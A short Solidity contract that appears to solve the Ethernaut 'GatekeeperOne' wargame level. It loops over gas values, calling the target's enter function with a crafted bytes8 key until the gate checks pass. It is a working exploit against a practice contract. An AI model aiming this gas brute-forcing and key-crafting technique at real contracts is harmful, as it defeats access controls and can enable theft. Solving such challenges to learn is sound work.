// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

contract GateKeeperOneAttack {
    bytes8 private key = 0x000000010000D218;

    function attack(address target) external {
        for (uint256 i = 0; i < 8191; i++) {
            (bool success,) = target.call{gas: i + 8191 * 10}(
                abi.encodeWithSignature("enter(bytes8)", key)
            );
            if (success) {
                break;
            }
        }
    }
}